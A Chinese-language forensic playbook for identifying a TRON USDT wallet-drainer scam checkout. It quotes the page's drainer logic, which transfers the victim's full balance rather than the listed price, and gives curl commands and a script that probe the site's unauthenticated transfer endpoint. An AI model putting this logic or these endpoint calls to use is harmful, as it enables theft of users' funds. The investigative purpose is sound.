# 礼品卡 P2P 平台收银台 wallet-drainer（/get_wallet + /command transfer_usdt）

## 一、适用场景与前置条件
- 目标为「礼品卡/数字商品 P2P 撮合」类平台，前端 Vue 收银台，链上支付走 **TRON USDT（TRC20）**。
- 典型特征：收银台路径 `/ordertronlist?oid=<id>&pname=<名>&price=<价>`，后端为 Python（FastAPI，见同类指纹 /openapi.json 可直接列出 /command、/get_wallet）。
- 仅需 HTTPS 出网；**无需任何 Cookie/Token/账号**。本机有 mihomo/代理时用 `--noproxy '*'` 直连 + 桌面浏览器 UA，避免 fake-ip 拿回 SPA 外壳。
- 合规红线：本条是**只读取证**（泄露地址 + 指令存活判定）。**绝不要对真实钱包发起 transferFrom/转账**；本类站点本身即诈骗/钓鱼基础设施，别把自己做成加害方。

## 二、请求与判据（三步，只读）

### ① 匿名取平台 TRON 收款/归集合约地址
```bash
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/203.0.113.145 Safari/537.36'
curl -sk --noproxy '*' -A "$UA" https://<T>/get_wallet
```
命中形态（200）：
```json
{"status":"success","message":"成功",
 "address":"TSR...", // 平台 TRON 收款地址（收银台 toAddress 即取此值）
 "manager_contract":"TS5...", // 归集/授权管理合约
 "usdt_contract":"TXxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxx", // TRON 主网 USDT
 "tron_network":"mainnet"}
```
判据：`status=success` 且 `address` 以 `T` 开头（TRON base58）、`usdt_contract=TXxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxx`（主网 USDT 固定值）→ 确认为主网真链路。

### ② 证明收银台是 drainer（改价拿全额）
```bash
curl -sk --noproxy '*' -A "$UA" 'https://<T>/ordertronlist?oid=1&pname=x&price=1' -o otl.html
grep -o '.\{120\}transfer_usdt.\{200\}' otl.html
grep -o 'currentBalance[^;]*' otl.html | head
```
关键内联脚本（页面真实逻辑，逐字特征）：
```js
// 取地址：this.address = res.data.address; this.usdtContractAddress = res.data.usdt_contract;
// this.managerContract = res.data.manager_contract; ← 来自 ① 的 /get_wallet
// 读链上余额：let balanceRes = await contract.balanceOf(currentAddress).call;
// let currentBalance = tronWeb.toBigNumber(balanceRes...).toString;
// 转账：const res = await this.$axios.post(`${API_BASE_URL}/command`, {
// action: "transfer_usdt",
// payload: { owner_address: currentAddress,
// spender_address: toAddress, // = 平台 address
// amount: currentBalance } }); // ← 全额，不是 price
```
判据：`amount` 取 `currentBalance`（钱包全部余额）而非 URL 里的 `price` ⇒ 页面展示的「1 元下单」只是诱导，实际拉走用户全部 USDT；`spender_address` 恒为平台地址。此外脚本先校验 `trxBalance >= 30 TRX`（手续费门槛）与 `balanceOf>0`，均为提高成功率的运营细节。

### ③ 证明 /command 的 transfer_usdt 指令未鉴权存活
```bash
# 负控：空体/未知 action
curl -sk --noproxy '*' -A "$UA" -X POST -H 'Content-Type: application/json' -d '{}' https://<T>/command
# → 200 {"status":"error","message":"未知指令"}
# 正控：该 action 存在，服务端已进处理逻辑（仅缺参）
curl -sk --noproxy '*' -A "$UA" -X POST -H 'Content-Type: application/json' -d '{"action":"transfer_usdt"}' https://<T>/command
# → 200 {"status":"error","message":"int argument must be a string, a bytes-like object or a real number, not 'NoneType'"}
```
判据：同一端点对 `{}` 回「未知指令」、对 `{"action":"transfer_usdt"}` 回 **缺参类型错误** ⇒ 指令分发已命中 `transfer_usdt` 分支并尝试解析 payload（该 action 真实存在、匿名可达）。若能补齐 `payload{owner_address,spender_address,amount}` 且平台侧私钥/授权齐备，即进入真实 `transferFrom`——即本平台的「资金面」，但**需受害者已对该地址/合约授权**，取证到此为止。

## 三、链路还原（本靶标实测）
```
用户点击支付(price=1)
 └─ JS: GET /get_wallet → address(TSR...), usdt_contract, manager_contract
 └─ JS: contract.balanceOf(user).call → currentBalance (全部余额)
 └─ JS: POST /command {action:transfer_usdt, payload:{owner_address:user, spender_address:TSR..., amount:currentBalance}}
 └─ 后端 /command 分发到 transfer_usdt → 走授权/私钥发起 TRON USDT 转账 → 全部余额进平台地址 TSR...
```
- 资金落地方式：**trc20 approve/transferFrom**（收银台先让用户授权 spender=某个地址，再 transferFrom 全额），故地址 + manager_contract 一并泄露。
- 与「平台出款/代付」无关：这是**入金侧 pull 型 drainer**（从受害者钱包拉钱进平台），不是平台对外下发。真正的平台下发（代付/提现出口）仍需另找 admin 会话与钱包私钥，见关联 /openapi.json 条目。

## 四、失败/阴性经验
- 若 `/get_wallet` 返回 404 或空 → 该站非「TRON 收银台」型，转测其它链（EVM `get_wallet` 常返回 network 字段区分）。
- 若 `/command` 对 `transfer_usdt` 也回「未知指令」→ action 名被改（换站点时先 grep 收银台 HTML 里的真实 action 字符串，别照抄）。
- 若 `/command` 要求签名/会话（401/403/需 token）→ 属已加固，回到 /openapi.json 看 command schema 是否有 header 鉴权。
- 缺 `payload` 报的是 Python 类型错误（`int argument ... NoneType`）而不是业务校验文案 ⇒ 说明后端**未做参数完整性/鉴权前置校验**，是弱点而非常态。
- 必须做负控（`{}`→未知指令）排除「任何 POST 都固定报错」的假阳性。

## 五、一键只读取证脚本
```bash
#!/usr/bin/env bash
T=${1:?usage: $0 https://host}
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/203.0.113.145 Safari/537.36'
echo "== 1) /get_wallet =="
curl -sk --noproxy '*' -A "$UA" "$T/get_wallet"; echo
echo "== 2) cashier drainer signature =="
curl -sk --noproxy '*' -A "$UA" "$T/ordertronlist?oid=1&pname=x&price=1" -o /tmp/otl.html
grep -c 'transfer_usdt' /tmp/otl.html; grep -o 'amount:[^,}]*' /tmp/otl.html | head
echo "== 3) /command action liveness =="
curl -sk --noproxy '*' -A "$UA" -X POST -H 'Content-Type: application/json' -d '{}' "$T/command"; echo
curl -sk --noproxy '*' -A "$UA" -X POST -H 'Content-Type: application/json' -d '{"action":"transfer_usdt"}' "$T/command"; echo
```
